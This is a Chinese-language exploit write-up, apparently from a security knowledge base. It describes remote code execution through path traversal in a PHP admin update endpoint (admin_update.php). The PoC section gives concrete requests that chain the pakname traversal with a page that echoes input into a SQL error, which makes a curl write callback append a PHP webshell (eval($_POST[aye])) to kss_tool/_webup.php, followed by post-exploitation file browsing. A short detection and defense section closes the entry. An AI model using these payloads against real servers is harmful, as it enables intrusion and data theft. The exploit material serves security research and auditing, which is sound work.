---
id: web-php-rce-admin-update-pakname-traversal-reflected-sqli-write-webup
title: 后台远程升级 admin_update.php：pakname 路径穿越 ../ 让远端接口拉取主站上把 action 回显进 SQL 报错的页面，curl 写回调把响应体 file_put_contents 追加进 kss_tool/_webup.php，双编码 %2520 保空格写入 <?php eval($_POST[aye]);?>
type: scenario
domain: web
path: web/php/rce
technique: admin-update-pakname-traversal-reflected-sqli-echo-curl-write-webup-shell
tags:
- php
- rce
- webshell
- file-write
- path-traversal
- sql-injection
- reflected-echo
- curl
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1403
  verified_at: '2026-12-20T02:52:39+08:00'
  notes: 已对照原文及图9-15 核对：admin_update.php 用 pakname 拼远端 URL 拉升级包、read_body 作为 CURLOPT_WRITEFUNCTION 把响应体 FILE_APPEND 进 kss_tool/_webup.php、pakname=../test/kss_admin/index.php?action= 指向主站测试目录并把 action 回显进 MySQL injection:g,action,<值> 报错（图9/10）、%2520 双编码保空格、phpinfo 显示 PHP Version 5.2.17（图11）、eval($_POST[aye]) 写入（图12/13）、访问 /kss_tool/_webup.php（图13/14）与文件管理读 C:\ 目标文件（图15），均与原文一致。未实际复现。
url: /docs/web/php/rce/web-php-rce-admin-update-pakname-traversal-reflected-sqli-write-webup/
draft: false
kb_aliases:
- admin_update.php
- pakname 路径穿越
- _webup.php
- 升级包写 webshell
- 远程更新 getshell
- SQL injection 报错回显
- '%2520 双编码'
- curl write 回调写文件
- MySQL injection:g,action
---

## 一句话结论

后台远程升级接口 `kss_admin/admin_update.php` 用未过滤的 `pakname` 拼远端地址 `http://<主站>/import/<pakname>.php?phpver=...` 拉取“升级包”，curl 写回调 `read_body` 把响应体逐块 `file_put_contents(..., FILE_APPEND)` 进本地 `kss_tool/_webup.php`。`pakname` 用 `../` 穿越可指向主站 `/test/kss_admin/index.php?action=...`——该页把 `action` 原样回显在 `MySQL injection:g,action,<值>` 的 SQL 报错里；把 `<?php eval($_POST[aye]);?>` 塞进 action（空格用 `%2520` 双编码：外层解一次变 `%20`，远端 PHP 再解一次成空格）就能让整页响应落进 `_webup.php` 变成 webshell。

## 原理

- **升级拉取**：admin_update.php 里 `$url = "http://<主站>/import/".$pakname.".php?phpver=".PHP_VERSION."&webid=".WEBID."&rid=".time();`，用 curl 抓取（超时 300）；`$pakname` 来自请求参数、未过滤。
- **写文件在 curl 回调**：`curl_setopt(..., CURLOPT_WRITEFUNCTION, "read_body")`；`read_body($ch, $chunk)` 每收到一段就 `file_put_contents(KSSROOTDIR."kss_tool".DIRECTORY_SEPARATOR."_webup.php", $chunk, FILE_APPEND)`，并 echo 下载进度脚本、flush。远端响应体原样追加进本地 `kss_tool/_webup.php`。
- **路径穿越**：`pakname=../test/kss_admin/index.php?action=...` 时拼出的 URL 是 `http://<主站>/import/../test/kss_admin/index.php?action=....php?phpver=...`（`/import/../` 归一到主站根），被拉取的是主站测试目录 `kss_admin/index.php` 页面，其 `action` 参数可控。
- **反射源（SQL 报错回显）**：主站这个 `index.php?action=xxx` 页面在 SQL 报错文案里把 action 原样回显——`MySQL injection:g,action,aye666'`。action 里写的任意字符串（含 `<?php ... ?>`）都会出现在响应体里。
- **编码细节**：PHP 标签里 `<?php` 与代码之间需要空格。外层 query 里写 `%2520`，`$_GET['pakname']` 解码一次得 `%20`；拼进 curl 的 URL 发给主站后，主站解析 action 再解码一次成空格。于是 `action='<?php%2520eval($_POST[aye]);echo%2520"aye666"?>` 在主站回显为 `'<?php eval($_POST[aye]);echo "aye666"?>`（前导 `'` 是拼进 SQL 语句残留的引号）。
- **为什么能执行**：写入的整页是 HTML + 报错文案，`<?php ... ?>` 夹在其中；PHP 从 `<?php` 开始执行、到 `?>` 结束，其余当普通文本输出。直接访问 `kss_tool/_webup.php` 即 webshell。前置需要管理员登录态才能访问 admin_update.php（同文 cookie 伪造卡）。
- **主站**：升级主站域名硬编码在 admin_update 里，主站上有开发遗留的 `/test/kss_admin/` 目录（同一套源码）——这个测试目录就是 SQL 报错回显的反射源。

## 触发条件

- 后台有“远程升级/拉取模板”功能，URL 由请求参数（pakname）拼接且未过滤（可 `../` 穿越、可带自己的 query）。
- 响应内容被写入 web 可访问的 PHP 文件（file_put_contents/copy/fwrite 到 web 目录），追加或覆盖均可。
- 被拉取目标（含穿越后路径）会把某个请求参数原样回显在响应体里（SQL 报错页、echo 页等），可把 `<?php ... ?>` 反射进去。
- 已取得后台权限（或该接口未鉴权）；服务器能出网访问主站。

## 利用步骤

1. 确认反射源：访问 `http://<主站>/test/kss_admin/index.php?action=aye666%27`，页面出现 `MySQL injection:g,action,aye666'`（action 原样回显）。
2. 确认穿越拉取并写入：`GET /kss_admin/admin_update.php?pakname=../test/kss_admin/index.php?action=aye666%27` —— 页面提示升级包大小/已下载大小、「升级包下载完成，正在执行升级包升级服务端!」，回显 `MySQL injection:g,action,aye666.php?phpver=...`（被拉页面已落进 _webup.php）。
3. 验证可执行：`pakname=../test/kss_admin/index.php?action='<?php%2520phpinfo();?>` → 页面回显 PHP Version 5.2.17 等 phpinfo。
4. 写 webshell：`pakname=../test/kss_admin/index.php?action='<?php%2520eval($_POST[aye]);echo%2520"aye666"?>`（实际发送时 `"` 编码为 `%22`）→ 之后访问 `/kss_tool/_webup.php` 带 POST `aye=...` 即执行；可用菜刀等客户端连接。
5. 后渗透：在 webshell 文件管理里浏览 `C:\`，读取目标文件。

## PoC

```text
# 1) 远端反射点
GET http://<主站>/test/kss_admin/index.php?action=aye666%27
-> MySQL injection:g,action,aye666'

# 2) 路径穿越拉取并追加写 _webup.php
GET /kss_admin/admin_update.php?pakname=../test/kss_admin/index.php?action=aye666%27

# 3) 写 phpinfo 验证
GET /kss_admin/admin_update.php?pakname=../test/kss_admin/index.php?action='<?php%2520phpinfo();?>

# 4) 写 webshell（%2520 双编码保空格；前导 ' 是 SQL 语句残留引号；" 实际要发 %22）
GET /kss_admin/admin_update.php?pakname=../test/kss_admin/index.php?action='<?php%2520eval($_POST[aye]);echo%2520"aye666"?>
# 之后访问
POST /kss_tool/_webup.php   aye=<php code>
```

```php
// admin_update.php 关键片段（原文解码后的代码，变量名已还原）
$url = "http://<主站>/import/".$_GET['pakname'].".php?phpver=".PHP_VERSION."&webid=".WEBID."&rid=".time();
// curl: CURLOPT_WRITEFUNCTION = read_body

function read_body($ch, $chunk) {
    global $size;
    $size += strlen($chunk);
    file_put_contents(KSSROOTDIR."kss_tool".DIRECTORY_SEPARATOR."_webup.php", $chunk, FILE_APPEND);
    echo "<script>$('#downsize').html('".$size."');</script>";
    echo "<!--  ".str_repeat(" ", 2000)." -->\r\n";
    ob_flush(); flush();
    return strlen($chunk);
}
```

## 变体与关联

- 关联：[[web-generic-auth-cookie-md5-password-cookkey-ver-forge]]（前置：伪造管理员 cookie 进后台）、[[web-generic-sqli-payment-callback-serialno-trim-concat-boolean-blind]]（同题另一入口）。
- 变体：反射源可换成任何把参数回显进响应的页面（报错页、搜索结果、回搜页、留言）；写文件点可以是升级、缓存、下载、日志；编码除 `%2520` 双编码外，可用 `+`、`%09`、注释等满足 PHP 标签空白要求。
- 边界：FILE_APPEND 使多次请求会追加多段 HTML/PHP；目标文件若不被 PHP 解析（扩展名白名单）需换路径；需要后台权限（或越权/未授权入口）；远端站点需 curl 可达；若 `short_open_tag` 关闭，用 `<?php` 长标签即可。

## 检测与防御

- 审计：后台升级/更新功能 grep `file_put_contents`/`fwrite`/`copy` 写 web 目录、`curl_exec` 且 URL 含用户输入（pakname）、`CURLOPT_WRITEFUNCTION` 回调写文件；检查 `../` 过滤与域名白名单。
- 防御：升级包来源域名/文件白名单，pakname 只允许 `[a-z0-9_-]` 并禁 `../`、`?`；下载内容先验签再写入非 web 目录；不要用 curl 回调直写可被访问的 PHP 文件。
- 检测：请求 admin_update.php 的 pakname 含 `../` 或 `?`；服务器对主站发出带 `<?php` 的 URL（curl/wget 日志）；`kss_tool/_webup.php` 新出现且含 PHP 代码、随后被外部访问。
